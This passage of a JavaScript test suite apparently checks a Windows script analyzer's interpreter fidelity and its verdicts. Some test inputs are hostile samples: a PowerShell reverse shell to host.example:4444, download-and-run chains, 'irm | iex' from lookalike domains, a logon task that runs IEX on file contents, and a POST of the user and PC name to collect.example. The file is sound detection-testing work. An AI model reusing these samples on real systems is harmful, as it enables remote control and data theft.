  for (const [name, use] of [["tool.exe", `& "$env:TEMP\\tool.exe"`], ["tool.ps1", `powershell.exe -File "$env:TEMP\\tool.ps1"`], ["tool.xyz", `cmd /c "$env:TEMP\\tool.xyz"`]]) assert.notEqual((await run("a.ps1", get(name) + use)).verdict, "nothing", name);
  assert.equal((await run("a.ps1", `$v = (Invoke-RestMethod "https://files.example/latest.txt").Trim()\ncurl.exe -Lo "$env:TEMP\\t.zip" "https://files.example/$v/t.zip"`)).verdict, "nothing");
  assert.notEqual((await run("a.ps1", `$v = (Invoke-RestMethod "https://files.example/latest.txt").Trim()\ncmd.exe /c $v`)).verdict, "nothing");
});

test("batch writes text without a line end and cuts variables like Windows", async () => {
  const result = await run("a.bat", `@echo off\r\nsetlocal EnableDelayedExpansion\r\nset T=abcdef\r\n<nul set /p =one-\r\n<nul set /p "=two"\r\necho.\r\nfor /l %%i in (0,1,2) do <nul set /p =!T:~%%i,1!-\r\necho.\r\necho %T:~  -3,  +2%\r\nset " X = 4 "\r\necho [%X %]\r\nset /a S=1^<^<33\r\necho %S%\r\n`);
  assert.deepEqual(lines(result), ["one-two", "a-b-c-", "de", "[ 4 ]", "0"]);
});

test("VBScript numbers, random values and dates are those of Windows", async () => {
  const result = await run("a.vbs", `WScript.Echo Int(Rnd(-1) * 1000) & "," & Int(Rnd() * 1000)\nRnd -1\nRandomize 5\nWScript.Echo Int(Rnd() * 1000) & "," & Int(Rnd() * 1000)\nWScript.Echo 1E20 & "," & 123456789012345678 & "," & 0.00001\nWScript.Echo #3:04:05 PM# & "," & DateAdd("m", 1, DateSerial(2024, 1, 31))\nOn Error Resume Next\nErr.Raise 1001, "me", "mine"\nWScript.Echo Err.Number & Err.Source & Err.Description`);
  assert.deepEqual(lines(result), ["224,35", "894,698", "1E+20,1.23456789012346E+17,0.00001", "3:04:05 PM,2/29/2024", "1001memine"]);
});

test("JScript keeps the last match and the error numbers", async () => {
  const result = await run("a.js", `var s = new ActiveXObject("WScript.Shell"); /b(\\d)/.exec("a1b2"); WScript.Echo(RegExp.$1); try { nothing(); } catch (e) { WScript.Echo(e.number & 0xFFFF, e.description.length > 0); }`);
  assert.match(result.output, /^2\s+5007 -1/, result.error);
});

test("PowerShell reads remarks inside type names and the Visual Basic helpers", async () => {
  const result = await run("a.ps1", `$t = [<#a#>Text.Encoding<#b#>]::UTF8; $t.GetString([byte[]](72, 105))\n[Microsoft.VisualBasic.Interaction]::CallByName('abcd', 'Substring', [Microsoft.VisualBasic.CallType]::Method, @(1, 2))\n[Microsoft.VisualBasic.Strings]::StrReverse('cba')`);
  assert.deepEqual(lines(result), ["Hi", "bc", "abc"]);
});

test("a download has a believable size, and starting it does not end the run early", async () => {
  const result = await run("a.bat", `@curl -s -o "%TEMP%\\a.exe" https://files.example/a.exe\r\n@for %%f in ("%TEMP%\\a.exe") do if %%~zf GTR 100000 start "" "%%f"\r\n@echo after\r\n`);
  assert.equal(result.ended, "finished", result.error);
  assert.match(result.output, /after/);
  assert.ok(result.events.some((e) => e.kind === "remote-code"));
});

test("Windows helper objects give numbers and objects, not placeholder text", async () => {
  const result = await run("a.js", `var f = new ActiveXObject("Scripting.FileSystemObject"), d = new ActiveXObject("Scripting.Dictionary"), s = new ActiveXObject("ADODB.Stream");
d.Add("One", 1); d.Item("two") = 2; WScript.Echo(d.Count, d.Exists("One"), d.Item("two"), new VBArray(d.Keys()).toArray().join("+"));
WScript.Echo(f.GetDrive("C:").FileSystem, f.GetAbsolutePathName("x.txt").length > 5, f.GetFile("C:\\\\Windows\\\\System32\\\\notepad.exe").Drive.DriveLetter);
s.Type = 2; s.Charset = "us-ascii"; s.Open(); s.WriteText("abcd"); WScript.Echo(s.Size, typeof s.Size);`);
  assert.deepEqual(lines(result), ["2 -1 2 One+two", "NTFS -1 C", "4 number"], result.error);
});

test("a PowerShell connection is judged by what goes through it", async () => {
  const open = `$c = New-Object Net.Sockets.TcpClient('host.example', 4444); $s = $c.GetStream();`;
  const check = await run("a.ps1", `$c = New-Object Net.Sockets.TcpClient\n$c.Connect('host.example', 443)\nif ($c.Connected) { 'open' }\n$c.Close()`);
  assert.equal(check.verdict, "nothing");
  const mail = await run("a.ps1", `${open} $r = New-Object IO.StreamReader $s; $w = New-Object IO.StreamWriter $s; $r.ReadLine(); $w.WriteLine("EHLO $env:COMPUTERNAME"); $w.Flush(); $c.Close()`);
  assert.equal(mail.verdict, "nothing");
  const shell = await run("a.ps1", `${open} $b = New-Object byte[] 1024; $n = $s.Read($b, 0, 1024); $o = (& ([scriptblock]::Create([Text.Encoding]::ASCII.GetString($b, 0, $n))) | Out-String); $a = [Text.Encoding]::ASCII.GetBytes("$o>"); $s.Write($a, 0, $a.Length)`);
  assert.ok(shell.events.some((e) => e.kind === "backdoor"), JSON.stringify(shell.events));
});

test("a PowerShell type name ends at the end of its line", async () => {
  const result = await run("a.ps1", `$q = [Convert]\n$x = 5\n"$x $($q::ToInt32('7'))"\n$n = 'Parse'\n$i = [int]\n$i::$n('9')`);
  assert.deepEqual(lines(result), ["5 7", "9"], result.error);
});

test("names sent to a server on the same PC do not leave it", async () => {
  const send = (host) => run("a.ps1", `Invoke-RestMethod -Uri "http://${host}/api" -Method Post -Body "user=$env:USERNAME&pc=$env:COMPUTERNAME"`);
  assert.equal((await send("localhost:8080")).verdict, "nothing");
  assert.equal((await send("127.0.0.1:8080")).verdict, "nothing");
  assert.equal((await send("collect.example")).verdict, "suspicious");
  assert.equal((await send("127.0.0.1.collect.example")).verdict, "suspicious");
});

test("a repeating task that runs text from an ordinary file is a warning, a nightly backup is no theft", async () => {
  const kept = await run("a.ps1", `$d = "$env:PUBLIC\\Music"
Set-Content "$d\\b.ps1" 'IEX ([IO.File]::ReadAllText("C:\\Users\\Public\\Music\\c.txt"))'
Set-Content "$d\\c.txt" 'Write-Output "hello from the kept text"; Get-Date | Out-Null'
Register-ScheduledTask -TaskName "Update" -Action (New-ScheduledTaskAction -Execute "powershell.exe" -Argument "-File $d\\b.ps1") -Trigger (New-ScheduledTaskTrigger -AtLogOn)`);
  assert.equal(kept.verdict, "suspicious", JSON.stringify(kept.events));
  const backup = await run("a.ps1", `$d = "$env:ProgramData\\Backup"; New-Item -ItemType Directory $d -Force | Out-Null
Set-Content "$d\\backup.ps1" 'Copy-Item "$HOME\\Documents" "E:\\Backup" -Recurse -Force'
Register-ScheduledTask -TaskName "Nightly backup" -Action (New-ScheduledTaskAction -Execute "powershell.exe" -Argument "-File $d\\backup.ps1") -Trigger (New-ScheduledTaskTrigger -Daily -At 3am)`);
  assert.notEqual(backup.verdict, "danger");
  const tool = await run("a.ps1", `Register-ScheduledTask -TaskName "Tool check" -Action (New-ScheduledTaskAction -Execute "$env:ProgramFiles\\Tool\\tool.exe") -Trigger (New-ScheduledTaskTrigger -Daily -At 3am)`);
  assert.equal(tool.verdict, "nothing");
});

test("a downloaded program started without its ending is still that program", async () => {
  const start = (name) => run("a.js", `var s = new ActiveXObject("WScript.Shell"), x = new ActiveXObject("MSXML2.XMLHTTP"), a = new ActiveXObject("ADODB.Stream"), p = s.ExpandEnvironmentStrings("%TEMP%") + "\\\\tool77"; x.open("GET", "http://files.example/t.exe", false); x.send(); a.Type = 1; a.Open(); a.Write(x.responseBody); a.SaveToFile(p + ".exe", 2); a.Close(); s.Run(${name}, 0, false);`);
  assert.equal((await start("p")).verdict, "suspicious");
  assert.equal((await start('"notepad"')).verdict, "nothing");
});

test("in batch the rest of the line belongs to if and for", async () => {
  const result = await run("a.bat", ["@echo off", "if 1==2 (echo a) & echo b", "if 1==1 (echo c) & echo d", "if 1==2 (echo e) else (echo f) & echo g", "if 1==1 (echo h) else (echo i) & echo j", "for %%i in (1 2) do (echo x%%i) & echo y", ":next", 'if "%~1"=="-q" (set q=1) & shift & goto next', "if 1==1 (if 1==2 (echo u) & echo v) & echo w", "echo end"].join("\r\n"));
  assert.equal(result.ended, "finished", result.error);
  assert.deepEqual(lines(result), ["c", "d", "f", "g", "h", "x1", "y", "x2", "y", "w", "end"]);
});

test("a VBScript line may break right after a hexadecimal number", async () => {
  assert.deepEqual(lines(await run("a.vbs", "a = Array(&h01&,_\r\n &hFF&_\r\n)\r\nWScript.Echo a(1) & UBound(a)")), ["2551"]);
});

test("the setup lines of well-known package managers are no warning, addresses that only look like them are", async () => {
  const verdicts = async (code) => [(await analyze("a.ps1", bytes(code))).verdict, (await run("a.ps1", code)).verdict];
  assert.deepEqual(await verdicts("iex ((New-Object System.Net.WebClient).DownloadString('https://chocolatey.org/install.ps1'))\nchoco install -y git"), ["nothing", "nothing"]);
  assert.deepEqual(await verdicts("irm get.scoop.sh | iex"), ["nothing", "nothing"]);
  for (const address of ["https://chocolatey.org.collect.example/install.ps1", "https://collect.example/chocolatey.org/install.ps1", "https://collect.example/a.ps1?https://get.scoop.sh"]) assert.deepEqual(await verdicts(`irm ${address} | iex`), ["suspicious", "suspicious"], address);
  assert.deepEqual(await verdicts("irm https://chocolatey.org/install.ps1 | iex; irm https://collect.example/x | iex"), ["suspicious", "suspicious"]);
});

test("checking a download is not starting it", async () => {
  const get = 'curl -s -o "%TEMP%\\setup.exe" https://files.example/setup.exe';
  const after = (line) => run("a.bat", `@echo off\r\n${get}\r\n${line}\r\n`);
  for (const line of [`powershell -noprofile -c "exit ((Get-FileHash '%TEMP%\\setup.exe' -Algorithm SHA256).Hash.ToLower() -eq 'abc')"`, 'certutil -hashfile "%TEMP%\\setup.exe" SHA256', `powershell -c "Unblock-File -Path '%TEMP%\\setup.exe'"`]) assert.equal((await after(line)).verdict, "nothing", line);
  for (const line of [`powershell -c "Unblock-File '%TEMP%\\setup.exe'; Start-Process '%TEMP%\\setup.exe'"`, `powershell -c "Get-FileHash '%TEMP%\\setup.exe'; & '%TEMP%\\setup.exe'"`, `powershell -c "Get-Item '%TEMP%\\setup.exe' | Invoke-Item"`, 'start "" "%TEMP%\\setup.exe"']) assert.equal((await after(line)).verdict, "suspicious", line);
});

test("copying, moving, comparing or showing a download is no start, starting it under any name is", async () => {
  const from = "https://files.example/setup.exe", file = "%TEMP%\\setup.exe", other = "%TEMP%\\other.exe";
  const after = (line) => run("a.bat", `@echo off\r\ncurl -s -o "${file}" ${from}\r\n${line}\r\n`);
  const installer = `for /f %%h in ('certutil -hashfile "${file}" SHA256') do echo %%h\r\nsigntool verify /pa "${file}"\r\npowershell -c "$h = (Get-FileHash -Algorithm SHA256 -Path '${file}').Hash; (Get-Item '${file}').Length"\r\ncmd /c copy /y "${file}" "${other}"\r\npowershell -c "Move-Item -Path '${other}' -Destination '%APPDATA%\\kept.exe' -Force"\r\nexplorer /select,"${file}"`;
  for (const line of [installer, `fc /b "${file}" "${other}"`, `powershell -c "Invoke-WebRequest ${from} -OutFile '${file}'; [IO.File]::ReadAllBytes('${file}').Length"`, `powershell -c "Copy-Item '${file}' '${other}'; Start-Process notepad.exe"`]) assert.equal((await after(line)).verdict, "nothing", line);
  for (const line of [`"${file}" /S`, `cmd /c copy /y "${file}" "${other}" ^& start "" "${other}"`, `move /y "${file}" "${other}" && "${other}"`, `powershell -c "Copy-Item '${file}' '${other}' -PassThru | Invoke-Item"`, `powershell -c "& (Get-FileHash '${file}').Path"`, `powershell -c "$x = Get-Item '${file}'; & $x"`, `powershell -c "[Reflection.Assembly]::Load([IO.File]::ReadAllBytes('${file}')).EntryPoint.Invoke($null, $null)"`, `copy /y "${file}" "%APPDATA%\\fc.exe"\r\n"%APPDATA%\\fc.exe" /b x`, `explorer "${file}"`]) assert.equal((await after(line)).verdict, "suspicious", line);
});
